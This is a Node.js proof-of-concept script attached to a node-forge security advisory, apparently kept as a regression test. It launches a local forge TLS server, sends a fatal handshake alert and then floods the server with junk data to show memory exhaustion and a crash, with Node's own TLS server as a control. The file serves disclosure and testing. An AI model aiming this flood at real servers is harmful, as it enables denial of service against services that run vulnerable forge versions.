// Security Advisory PoC
//
// https://github.com/digitalbazaar/forge/security/advisories/GHSA-j6v4-636h-2898
//
// Raiders (@Raiders0786)
//
// Regression tests: tests/unit/tls.js.
//
// Run: node tests/pocs/ghsa-j6v4-636h-2898.js forge
//
// Sends up to 600 MB on 127.0.0.1 and needs about 2 GB of free memory.

// Memory use and crash of a forge TLS server after a failed handshake.
//
//   npm install node-forge@1.6.0
//   node poc.js forge     the server uses forge, wired like the README net.Socket example
//   node poc.js node      control: the same attack on the TLS server of Node.js
//
// It uses only 127.0.0.1. It sends up to 600 MB and needs about 2 GB of free memory.
const net = require('net');
const tls = require('tls');
const {fork} = require('child_process');
const PORT = 7443;
const MB = 1024 * 1024;

if(process.argv[2] === 'server') {
  const forge = require(process.env.FORGE || '../../lib/index.js');
  const keys = forge.pki.rsa.generateKeyPair(2048);
  const cert = forge.pki.createCertificate();
  cert.publicKey = keys.publicKey;
  cert.serialNumber = '01';
  cert.validity.notBefore = new Date(Date.now() - 86400000);
  cert.validity.notAfter = new Date(Date.now() + 86400000);
  const name = [{name: 'commonName', value: 'localhost'}];
  cert.setSubject(name);
  cert.setIssuer(name);
  cert.sign(keys.privateKey, forge.md.sha256.create());
  const certPem = forge.pki.certificateToPem(cert);
  const keyPem = forge.pki.privateKeyToPem(keys.privateKey);

  let received = 0;
  const report = () => console.log(`  server: received ${Math.round(received / MB)} MB, ` +
    `memory (rss) ${Math.round(process.memoryUsage().rss / MB)} MB`);
  setInterval(report, 4000).unref();

  let server;
  if(process.argv[3] === 'node') {
    server = tls.createServer({cert: certPem, key: keyPem});
    server.on('tlsClientError', err => console.log('  server: error:', err.code));
  } else {
    server = net.createServer(socket => {
      const connection = forge.tls.createConnection({
        server: true,
        sessionCache: {},
        getCertificate: () => certPem,
        getPrivateKey: () => keyPem,
        connected: () => {},
        tlsDataReady: c => socket.write(c.tlsData.getBytes(), 'binary'),
        dataReady: c => c.data.getBytes(),
        closed: () => {
          console.log('  server: closed handler, closing the socket');
          socket.destroy();
        },
        error: (c, err) => console.log('  server: error handler:', err.message)
      });
      socket.on('data', data => {
        received += data.length;
        connection.process(data.toString('binary'));
      });
      socket.on('error', () => {});
    });
  }
  server.listen(PORT, '127.0.0.1', () => process.send('ready'));
} else {
  const kind = process.argv[2] || 'forge';
  console.log(`${kind} server`);
  const child = fork(__filename, ['server', kind]);
  let sent = 0;
  let done = false;
  const finish = text => {
    if(!done) {
      done = true;
      console.log(`  attacker: sent ${Math.round(sent / MB)} MB. ${text}`);
      child.kill();
    }
  };
  child.on('exit', code => finish(`The server process ended with exit code ${code}.`));
  child.on('message', () => {
    const socket = net.connect(PORT, '127.0.0.1', () => {
      // a fatal handshake_failure alert
      socket.write(Buffer.from('15030100020228', 'hex'));
      const junk = Buffer.alloc(65536, 0x41);
      const send = () => {
        while(!socket.destroyed && sent < 600 * MB) {
          sent += junk.length;
          if(!socket.write(junk)) {
            return socket.once('drain', send);
          }
        }
        if(!socket.destroyed) {
          setTimeout(finish, 2000, 'The server is still running.');
        }
      };
      setTimeout(send, 100);
    });
    socket.on('data', () => {});
    socket.on('error', () => {});
    socket.on('close', () => setTimeout(finish, 1000,
      'The server closed the connection and is still running.'));
  });
}
